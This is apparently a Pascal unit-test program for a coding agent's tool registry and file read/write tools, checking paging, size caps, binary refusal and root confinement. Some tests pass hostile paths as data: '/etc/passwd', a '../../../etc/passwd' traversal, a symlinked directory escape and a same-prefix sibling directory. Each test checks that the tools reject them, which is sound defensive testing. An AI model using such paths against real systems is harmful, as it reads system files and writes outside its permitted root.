program test_tools;

{$I nextpas.core.settings.inc}

uses
  nextpas.core.thread.init,
  nextpas.core.base,
  nextpas.core.exception,
  nextpas.core.fs,
  nextpas.core.sync,   { M13：并发门测的互斥 }
  nextpas.core.json,
  nextpas.core.json.value,
  nextpas.core.json.builder,
  nextpas.core.json.types,
  nextpas.core.path,
  nextpas.core.platform.env,
  nextpas.core.process,
  nextpas.core.process.sandbox,
  nextpas.core.platform.process.spawn,
  nextpas.core.image.base,
  nextpas.core.test,
  nextpas.core.text.conv,
  nextpas.core.async.cancellation,
  nextpas.core.thread,
  nextpas.core.thread.cancel,
  nextpas.core.thread.intf,
  nextpas.core.time,
  nextpas.core.time.cpu,
  code888.version,
  code888.config,
  code888.protocol,
  code888.protocol.types,
  code888.protocol.filechanges,
  code888.tools,
  code888.tools.base,
  code888.tools.errors,
  code888.tools.exec,
  code888.tools.fs,
  code888.tools.filechanges,
  code888.tools.lsp,
  code888.tools.meta,
  code888.tools.planmode,
  code888.tools.search,
  code888.tools.fuzzy,
  code888.tools.graph,
  code888.tools.mcp.store,
  code888.tools.mcp.config,
  code888.tools.mcp.runtime,
  code888.tools.mcp.wire,
  code888.tools.mcp.oauth,
  code888.hooks,
  nextpas.core.http.intf,
  nextpas.core.http.base,
  nextpas.core.http.client,
  nextpas.core.http.messages,
  nextpas.core.http.client.decorator,
  code888.tools.mcp,
  code888.tools.media,
  code888.tools.memory,
  code888.tools.registry,
  code888.tools.skill,
  code888.tools.question,
  code888.tools.patch,
  code888.tools.fetch,
  code888.tools.flock,
  code888.tools.git,
  code888.tools.converters,
  code888.tools.truncate,
  code888.tools.assemble,
  code888.runtime.ops,
  code888.shared.tokens,
  code888.shared.jsonscalar,
  code888.workspace.git,
  code888.session,
  code888.workspace.permission;

type
  { W2 fake HTTP client: canned status + body, zero net. Send-only override;
    sibling With* decorators unused on this path (inner nil). }
  TW2FakeHttp = class(THttpClientForwarder)
  private
    FBody: string;
    FStatus: THttpStatus;
  public
    constructor Create(const ABody: string; AStatus: THttpStatus);
    function Send(const AReq: IHttpRequest): IHttpResponse; override;
  end;

var
  T: TTestSuite;
  W2HookHits: Integer;

{ 测试临时目录：TMPDIR 优先（共享 /tmp 满时门测仍可跑；缺省回 GetTempDir）。 }
function MakeTmpDir: string;
begin
  Result := PathJoin2(GetTempDir, 'code888-test-tools-' + IntToStr(GetTickCount64));
  MkdirAll(Result, PermDirDefault);
end;

procedure CleanupTmpDir(const APath: string);
begin
  if DirectoryExists(APath) then
    RunIn('/usr/bin/rm', ['-rf', APath], GetTempDir);
end;

{ T2/T-24：仓根解析（经 ParamStr(0) 上溯 Makefile 标记；回退 CWD）。
  仅 core.path 门面 + System.ParamStr（无 SysUtils，守 check-modules RTL 禁令）。 }
function RepoRootDir: string;
var
  D, Parent: string;
begin
  D := PathDir(ParamStr(0));
  while (D <> '') and (not Exists(PathJoin(D, 'Makefile'))) do
  begin
    Parent := PathNormalize(PathJoin(D, '..'));
    if (Parent = '') or (Parent = D) then
      Break;
    D := Parent;
  end;
  if (D = '') or (not Exists(PathJoin(D, 'Makefile'))) then
    Exit('');
  Result := D;
end;

{ T-24 fake stdio MCP server（确定性 JSON-RPC；python3 解释执行）。 }
function FixtureMcpServerPath: string;
var
  D: string;
begin
  D := RepoRootDir;
  if D = '' then
    Exit('tests/tools/fixtures/mcp-fake-server/server.py');
  Result := PathJoin(D, 'tests/tools/fixtures/mcp-fake-server/server.py');
end;

function Python3Path: string;
begin
  if Exists('/usr/bin/python3') then
    Exit('/usr/bin/python3');
  if Exists('/usr/local/bin/python3') then
    Exit('/usr/local/bin/python3');
  Result := '';
end;

{ ── 注册表测试 ──────────────────────────────────────────────────────────── }

procedure TestRegisterFind;
var
  Invoke: TToolInvoke;
  Names: TStringArray;
  B: IJsonBuilder;
begin
  ClearTools;
  B := JsonBuilder(32);
  B.BeginObject; B.EndObject;

  CheckTrue(RegisterTool('TestTool', 'desc', TOwnedJson(B.ToString), pcRead, seNone, @ToolReadFile),
    'register ok');
  Invoke := FindTool('TestTool');
  CheckTrue(Assigned(Invoke), 'find ok');

  Names := ListTools;
  CheckEqual(1, Length(Names), '1 tool');
  CheckEqual('TestTool', Names[0], 'name');
  ClearTools;
end;

procedure TestRegisterEmptyName;
var
  B: IJsonBuilder;
begin
  ClearTools;
  B := JsonBuilder(32);
  B.BeginObject; B.EndObject;
  CheckFalse(RegisterTool('', 'desc', TOwnedJson(B.ToString), pcRead, seNone, @ToolReadFile),
    'empty name fails');
  ClearTools;
end;

procedure TestRegisterNilFunction;
var
  B: IJsonBuilder;
begin
  ClearTools;
  B := JsonBuilder(32);
  B.BeginObject; B.EndObject;
  CheckFalse(RegisterTool('Test', 'desc', TOwnedJson(B.ToString), pcRead, seNone, nil),
    'nil function fails');
  ClearTools;
end;

procedure TestFindUnknown;
begin
  ClearTools;
  CheckFalse(Assigned(FindTool('NoSuchTool')), 'unknown not found');
  ClearTools;
end;

{ ── K81：工具注册表对象收敛直测（刀 81 自裸全局数组收敛为 TToolRegistry
   所有者单例 + 自由函数薄委托；本组直测所有者对象本身） ────────────────── }

procedure TestK81RegistryObjectSemantics;
var
  R: TToolRegistry;
  B: IJsonBuilder;
  Inv1, Inv2: TToolInvoke;
  Spec: TToolSpec;
begin
  R := TToolRegistry.Create;
  try
    CheckEqual(0, R.Count, 'fresh registry empty');

    B := JsonBuilder(32);
    B.BeginObject; B.EndObject;
    Inv1 := @ToolReadFile;
    Inv2 := @ToolListDir;

    CheckTrue(R.RegisterCap('Probe', 'd', TOwnedJson(B.ToString), pcRead,
      seNone, Inv1, DefaultToolCapabilities), 'register ok');
    { 覆盖语义：同名重注册替换条目而非追加 }
    CheckTrue(R.RegisterCap('Probe', 'd2', TOwnedJson(B.ToString), pcWrite,
      seNone, Inv2, DefaultToolCapabilities), 're-register ok');
    CheckEqual(1, R.Count, 'override not append');
    CheckTrue(R.FindInvoke('Probe') = Inv2, 'invoke replaced');

    CheckFalse(Assigned(R.FindInvoke('NoSuch')), 'unknown invoke nil');
    CheckFalse(R.FindSpec('NoSuch', Spec), 'unknown spec false');

    R.Clear;
    CheckEqual(0, R.Count, 'clear empties');
    CheckFalse(Assigned(R.FindInvoke('Probe')), 'empty after clear');
  finally
    R.Free;
  end;
end;

procedure TestK81SingletonDelegation;
var
  B: IJsonBuilder;
  Spec: TToolSpec;
  Probe: TToolInvoke;
begin
  { 自由函数 API 经默认单例薄委托——公开面零变化的证据 }
  ClearTools;
  B := JsonBuilder(32);
  B.BeginObject; B.EndObject;
  Probe := @ToolListDir;
  CheckTrue(RegisterToolCap('k81_probe', 'd', TOwnedJson(B.ToString),
    pcRead, seNone, Probe, DefaultToolCapabilities), 'register via free fn');
  CheckTrue(FindToolSpec('k81_probe', Spec), 'spec found via free fn');
  CheckTrue(FindTool('k81_probe') = Probe, 'invoke roundtrip via free fn');
  ClearTools;
  CheckFalse(FindToolSpec('k81_probe', Spec), 'cleared via free fn');
end;

procedure TestOverwriteSameName;
var
  Invoke: TToolInvoke;
  B: IJsonBuilder;
  List: TStringArray;
begin
  ClearTools;
  B := JsonBuilder(32);
  B.BeginObject; B.EndObject;

  CheckTrue(RegisterTool('Overwrite', 'v1', TOwnedJson(B.ToString), pcRead, seNone, @ToolReadFile),
    'first register');
  CheckTrue(RegisterTool('Overwrite', 'v2', TOwnedJson(B.ToString), pcRead, seNone, @ToolListDir),
    'overwrite');

  Invoke := FindTool('Overwrite');
  CheckTrue(Assigned(Invoke), 'found after overwrite');

  List := ListTools;
  CheckEqual(1, Length(List), 'still 1 tool');
  ClearTools;
end;

{ ── ReadFile 测试 ───────────────────────────────────────────────────────── }

procedure TestReadFileOk;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir, FilePath: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    FilePath := PathJoinN([TmpDir, 'test.txt']);
    WriteFileText(FilePath, 'hello world', PermDefault);
    Ctx.LogicalRoot := TmpDir;

    TryJsonParse('{"path":"test.txt"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Result);
    CheckTrue(Ok, 'read ok');
    CheckTrue(Result.Ok, 'result ok');
    CheckEqual('hello world', Result.Text, 'content');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

procedure TestReadFileOutsideRoot;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"/etc/passwd"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Result);
    CheckFalse(Ok, 'outside root fails');
    CheckFalse(Result.Ok, 'result not ok');
    CheckTrue(Pos('outside', Result.Error) > 0, 'error mentions outside');
    CheckTrue(Pos(FsOutsideRootText('/etc/passwd'), Result.Error) > 0, 'readfile leg contains single-source');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ R719 越根文案单源（read/list/write 三腿同词消费；改词即本腿红；
  纯面全串钉住 + read/write 双真路含入落面等值；listdir 腿经同函数消费，纯面即钉住）。 }
procedure TestFsOutsideRootSingleSource;
begin
  CheckEqual('path outside logical root: x', FsOutsideRootText('x'), 'pure single-source');
end;

procedure TestReadFileMissingPath;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  Ok: Boolean;
begin
  { 全字段显式零值（FPC 局部 record 不自动清零；OnStream 垃圾指针会误过 Assigned） }
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := '/tmp';
  TryJsonParse('{}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Input := Doc.Root;
  Ok := ToolReadFile(Ctx, Input, Result);
  CheckFalse(Ok, 'missing path fails');
  CheckFalse(Result.Ok, 'result not ok');
  CheckTrue(Pos('path', Result.Error) > 0, 'error mentions path');
end;

{ B12：超大文件有界读——只读前 MAX-64 字节 + 精确 marker（省略数 = size-kept） }
procedure TestReadFileLargeCapped;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir, FilePath, Big: string;
  Ok: Boolean;
const
  kBigSize = 200000;
begin
  TmpDir := MakeTmpDir;
  try
    SetLength(Big, kBigSize);
    FillChar(Big[1], kBigSize, 'a');
    FilePath := PathJoinN([TmpDir, 'big.txt']);
    WriteFileText(FilePath, Big, PermDefault);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"big.txt"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok, 'large read ok');
    CheckTrue(Res.Ok, 'result ok');
    { R118：超大文件的默认读不再只回「N more bytes」，而是给**可继续读的位置**。
      原先的 marker 只说少了多少字节，模型据此无法接着读（分页路径反而有
      `Use offset=N`）。这里断言新契约的三要素都在。 }
    CheckTrue(Pos('Use offset=', Res.Text) > 0,
      'tells how to continue reading');
    CheckTrue(Pos('Lines 1-', Res.Text) > 0, 'says which lines were shown');
    CheckTrue(Length(Res.Text) <= MAX_TOOL_OUTPUT_BYTES, 'within cap');
    CheckTrue(Pos('a', Res.Text) = 1, 'head content');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B12：边界——恰帽全量无 marker；帽+1 进有界路 }
procedure TestReadFileCapBoundary;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir, FilePath, S: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    SetLength(S, MAX_TOOL_OUTPUT_BYTES);
    FillChar(S[1], MAX_TOOL_OUTPUT_BYTES, 'b');
    FilePath := PathJoinN([TmpDir, 'exact.txt']);
    WriteFileText(FilePath, S, PermDefault);
    TryJsonParse('{"path":"exact.txt"}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok and Res.Ok, 'exact cap ok');
    CheckEqual(S, Res.Text, 'exact cap full content');
    SetLength(S, MAX_TOOL_OUTPUT_BYTES + 1);
    FillChar(S[1], MAX_TOOL_OUTPUT_BYTES + 1, 'c');
    FilePath := PathJoinN([TmpDir, 'over.txt']);
    WriteFileText(FilePath, S, PermDefault);
    TryJsonParse('{"path":"over.txt"}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok and Res.Ok, 'over cap ok');
    CheckTrue(Pos('Use offset=', Res.Text) > 0,
      'over cap: tells how to continue');
    CheckTrue(Pos('Lines 1-', Res.Text) > 0,
      'over cap: says which lines were shown');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B12：二进制拒收——含 NUL 即具名拒绝（UTF-16 亦含 NUL，本工具只做 UTF-8） }
procedure TestReadFileBinaryRefused;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir, FilePath: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    FilePath := PathJoinN([TmpDir, 'bin.dat']);
    WriteFileText(FilePath, 'AB' + #0 + 'CD', PermDefault);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"bin.dat"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckFalse(Ok, 'binary refused');
    CheckFalse(Res.Ok, 'result not ok');
    CheckTrue(Pos('binary', Res.Error) > 0, 'error names binary');
    CheckTrue(Pos('bin.dat', Res.Error) > 0, 'error names file');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B12：空文件——成功返空串 }
procedure TestReadFileEmpty;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir, FilePath: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    FilePath := PathJoinN([TmpDir, 'empty.txt']);
    WriteFileText(FilePath, '', PermDefault);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"empty.txt"}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok and Res.Ok, 'empty ok');
    CheckEqual('', Res.Text, 'empty content');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B16：空文件 + 具名分页 → 成功返空串 }
procedure TestReadFilePageEmpty;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir, FilePath: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    FilePath := PathJoinN([TmpDir, 'empty.txt']);
    WriteFileText(FilePath, '', PermDefault);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"empty.txt","offset":1,"limit":5}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok and Res.Ok, 'empty page ok');
    CheckEqual('', Res.Text, 'empty page content');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B16：十行灯塔夹具（无收尾换行，兼覆无 LF 尾行规则） }
function MakePageFixture(const ADir: string): string;
var
  I: Integer;
  S: string;
begin
  S := '';
  for I := 1 to 10 do
  begin
    if I > 1 then
      S := S + #10;
    S := S + 'l' + IntToStr(I);
  end;
  Result := PathJoinN([ADir, 'page.txt']);
  WriteFileText(Result, S, PermDefault);
end;

{ B16：窗读——offset=3 limit=4 取 3-6 行 + 续读脚注（含总数） }
procedure TestReadFilePageWindow;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    MakePageFixture(TmpDir);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"page.txt","offset":3,"limit":4}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok and Res.Ok, 'page ok');
    CheckEqual('l3' + #10 + 'l4' + #10 + 'l5' + #10 + 'l6' + #10 +
      '(Showing lines 3-6 of 10. Use offset=7 to continue.)',
      Res.Text, 'page content + footer');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B16：尾窗——余下全纳 + 终局脚注 }
procedure TestReadFilePageTail;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    MakePageFixture(TmpDir);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"page.txt","offset":9,"limit":10}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok and Res.Ok, 'tail ok');
    CheckEqual('l9' + #10 + 'l10' + #10 + '(End of file - total 10 lines)',
      Res.Text, 'tail content + footer');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B16：无 limit——offset 起直读到尾 }
procedure TestReadFilePageNoLimit;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    MakePageFixture(TmpDir);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"page.txt","offset":8}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok and Res.Ok, 'no-limit ok');
    CheckEqual('l8' + #10 + 'l9' + #10 + 'l10' + #10 +
      '(End of file - total 10 lines)', Res.Text, 'no-limit content');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B16：offset 越界——具名失败并报总数 }
procedure TestReadFilePageOutOfRange;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    MakePageFixture(TmpDir);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"page.txt","offset":11,"limit":5}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckFalse(Ok, 'out of range fails');
    CheckFalse(Res.Ok, 'result not ok');
    CheckTrue(Pos('offset 11', Res.Error) > 0, 'error names offset');
    CheckTrue(Pos('10 lines', Res.Error) > 0, 'error names total');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B16：非法分页参数——fail-closed（零/字符串/小数） }
procedure TestReadFilePageInvalid;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir: string;

  function TryPage(const AJson, AMark: string): string;
  begin
    TryJsonParse(AJson, Doc);
    Input := Doc.Root;
    CheckFalse(ToolReadFile(Ctx, Input, Res), 'fails: ' + AMark);
    Result := Res.Error;
  end;

begin
  TmpDir := MakeTmpDir;
  try
    MakePageFixture(TmpDir);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    CheckTrue(Pos('offset', TryPage('{"path":"page.txt","offset":0}', 'offset 0')) > 0,
      'offset 0 names offset');
    CheckTrue(Pos('limit', TryPage('{"path":"page.txt","limit":0}', 'limit 0')) > 0,
      'limit 0 names limit');
    CheckTrue(Pos('integer', TryPage('{"path":"page.txt","offset":"3"}', 'offset str')) > 0,
      'offset str wants integer');
    CheckTrue(Pos('integer', TryPage('{"path":"page.txt","limit":2.5}', 'limit real')) > 0,
      'limit real wants integer');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B16：默认路零回归——无参数即 B12 字节语义，无分页脚注 }
procedure TestReadFilePageLegacyUntouched;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir: string;
  Ok: Boolean;
  I: Integer;
  Raw: string;
begin
  TmpDir := MakeTmpDir;
  try
    MakePageFixture(TmpDir);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"page.txt"}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok and Res.Ok, 'legacy ok');
    Raw := '';
    for I := 1 to 10 do
    begin
      if I > 1 then
        Raw := Raw + #10;
      Raw := Raw + 'l' + IntToStr(I);
    end;
    CheckEqual(Raw, Res.Text, 'legacy exact content');
    CheckTrue(Pos('Showing lines', Res.Text) = 0, 'no page footer');
    CheckTrue(Pos('End of file', Res.Text) = 0, 'no eof footer');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B16：二进制——NUL 在窗内拒收；仅跳过区含 NUL 则放行（嗅 served 窗） }
procedure TestReadFilePageBinary;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir, FilePath: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    FilePath := PathJoinN([TmpDir, 'bin2.dat']);
    WriteFileText(FilePath, 'A' + #0 + 'B' + #10 + 'clean2' + #10 + 'clean3', PermDefault);
    TryJsonParse('{"path":"bin2.dat","offset":1,"limit":1}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckFalse(Ok, 'NUL in window refused');
    CheckTrue(Pos('binary', Res.Error) > 0, 'error names binary');
    TryJsonParse('{"path":"bin2.dat","offset":2,"limit":2}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok and Res.Ok, 'clean window served');
    CheckEqual('clean2' + #10 + 'clean3' + #10 + '(End of file - total 3 lines)',
      Res.Text, 'clean window content');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B16：超长单行——首行截断服务 + capped 脚注（总数未知，不报 of） }
procedure TestReadFilePageByteCap;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir, FilePath, Big: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    SetLength(Big, 200000);
    FillChar(Big[1], 200000, 'a');
    FilePath := PathJoinN([TmpDir, 'longline.txt']);
    WriteFileText(FilePath, Big, PermDefault);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"longline.txt","offset":1,"limit":5}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok and Res.Ok, 'capped page ok');
    CheckTrue(Length(Res.Text) <= MAX_TOOL_OUTPUT_BYTES, 'within cap');
    CheckTrue(Pos('(Output capped at ' + IntToStr(MAX_TOOL_OUTPUT_BYTES) +
      ' bytes. Showing lines 1-1. Use offset=2 to continue.)', Res.Text) > 0,
      'cut footer');
    CheckTrue(Pos(' of ', Res.Text) = 0, 'no total when capped');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ B16：CRLF 无损——CR 保留拼回 }
procedure TestReadFilePageCrlf;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  TmpDir, FilePath: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    FilePath := PathJoinN([TmpDir, 'crlf.txt']);
    WriteFileText(FilePath, 'a' + #13 + #10 + 'b' + #13 + #10 + 'c', PermDefault);
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"crlf.txt","offset":2,"limit":2}', Doc);
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Res);
    CheckTrue(Ok and Res.Ok, 'crlf ok');
    CheckEqual('b' + #13 + #10 + 'c' + #10 + '(End of file - total 3 lines)',
      Res.Text, 'crlf lossless');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

{ ── IsPathSafe 回归测试（前缀边界 bug） ─────────────────────────────────── }

{ H2（2026-11-26 全仓审查）：父目录不存在时 IsPathSafe 跳过 canonical 校验，
  符号链接目录可越根写入。攻击：root/link -> /tmp/outside，随后写
  root/link/a/b/evil.txt —— 词法前缀看起来在 root 内，MkdirAll 却沿符号链接
  在根外建目录并落盘。本门钉住「父目录不存在」这条漏判路径。 }
procedure TestIsPathSafeSymlinkEscapeMissingParent;
var
  TmpRoot, Outside, LinkPath, Deep: string;
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Res: TToolResult;
  Ok: Boolean;
begin
  { 关键：Outside 必须**真的在 TmpRoot 之外**。踩过两次坑：
    ① MakeTmpDir 用 GetTickCount64，同毫秒两次调用返回同一路径（Outside
       建成 TmpRoot 自己，链接指向自身）；
    ② 把 Outside 放成 TmpRoot/outside —— 那仍在根内，越界根本不成立。
    这里用 TmpRoot 的**兄弟目录**（显式加后缀），保证确实分离。 }
  TmpRoot := MakeTmpDir;
  Outside := TmpRoot + '-outside';
  MkdirAll(Outside, PermDirDefault);
  try
    LinkPath := PathJoin2(TmpRoot, 'link');
    Symlink(Outside, LinkPath);
    { 关键：a/b 不存在 ⇒ 原实现在 Exists(DirPart)=False 时整段跳过 canonical。 }
    Deep := PathJoin2(PathJoin2(PathJoin2(LinkPath, 'a'), 'b'), 'evil.txt');
    CheckFalse(IsPathSafe(TmpRoot, Deep),
      'symlink dir escape via missing parent must be denied');
    { 正控：根内真实子目录仍须放行（防过度拒绝）。 }
    MkdirAll(PathJoin2(TmpRoot, 'inside'), PermDirDefault);
    CheckTrue(IsPathSafe(TmpRoot, PathJoin2(PathJoin2(TmpRoot, 'inside'), 'ok.txt')),
      'plain in-root path still allowed');
    { 端到端：ToolWriteFile 不得在根外落盘。 }
    Ctx.LogicalRoot := TmpRoot;
    TryJsonParse('{"path":"link/a/b/evil.txt","content":"pwned"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolWriteFile(Ctx, Input, Res);
    CheckFalse(Ok, 'write through symlinked dir rejected');
    CheckFalse(Res.Ok, 'result not ok');
    CheckFalse(Exists(PathJoinN([Outside, 'a', 'b', 'evil.txt'])),
      'nothing written into the symlink target');
  finally
    CleanupTmpDir(TmpRoot);
    CleanupTmpDir(Outside);
  end;
end;

procedure TestReadFilePrefixBoundary;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir, SiblingDir, EvilPath: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    { 创建同前缀兄弟目录：/tmp/code888-test-tools-XXX-evil }
    SiblingDir := TmpDir + '-evil';
    MkdirAll(SiblingDir, PermDirDefault);
    EvilPath := PathJoinN([SiblingDir, 'secret.txt']);
    WriteFileText(EvilPath, 'stolen', PermDefault);

    Ctx.LogicalRoot := TmpDir;
    { 尝试用绝对路径读兄弟目录下文件——不得因前缀匹配通过 }
    TryJsonParse('{"path":"' + EvilPath + '"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Result);
    CheckFalse(Ok, 'prefix boundary: sibling rejected');
    CheckFalse(Result.Ok, 'result not ok');
    CheckTrue(Pos('outside', Result.Error) > 0, 'error mentions outside');
  finally
    CleanupTmpDir(TmpDir);
    CleanupTmpDir(TmpDir + '-evil');
  end;
end;

procedure TestReadFileTraversalEscape;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    Ctx.LogicalRoot := TmpDir;
    { .. 遍历逃逸 }
    TryJsonParse('{"path":"../../../etc/passwd"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolReadFile(Ctx, Input, Result);
    CheckFalse(Ok, 'traversal rejected');
    CheckFalse(Result.Ok, 'result not ok');
    CheckTrue(Pos('outside', Result.Error) > 0, 'error mentions outside');
  finally
    CleanupTmpDir(TmpDir);
  end;
end;

procedure TestWriteFilePrefixBoundary;
var
  Ctx: TToolContext;
  Input: TJsonValue;
  Doc: IJsonDocument;
  Result: TToolResult;
  TmpDir, SiblingDir, EvilPath: string;
  Ok: Boolean;
begin
  TmpDir := MakeTmpDir;
  try
    SiblingDir := TmpDir + '-evil';
    MkdirAll(SiblingDir, PermDirDefault);
    EvilPath := PathJoinN([SiblingDir, 'evil.txt']);

    Ctx.LogicalRoot := TmpDir;
    TryJsonParse('{"path":"' + EvilPath + '","content":"pwned"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Input := Doc.Root;
    Ok := ToolWriteFile(Ctx, Input, Result);
    CheckFalse(Ok, 'write prefix boundary: sibling rejected');
    CheckFalse(Result.Ok, 'result not ok');
    CheckFalse(Exists(EvilPath), 'evil file not created');
  finally
    CleanupTmpDir(TmpDir);
    CleanupTmpDir(TmpDir + '-evil');
  end;
end;

{ R2-Task1 条1：退化根直断言（core PathWithinRoot 单源语义：空根仅空对空、
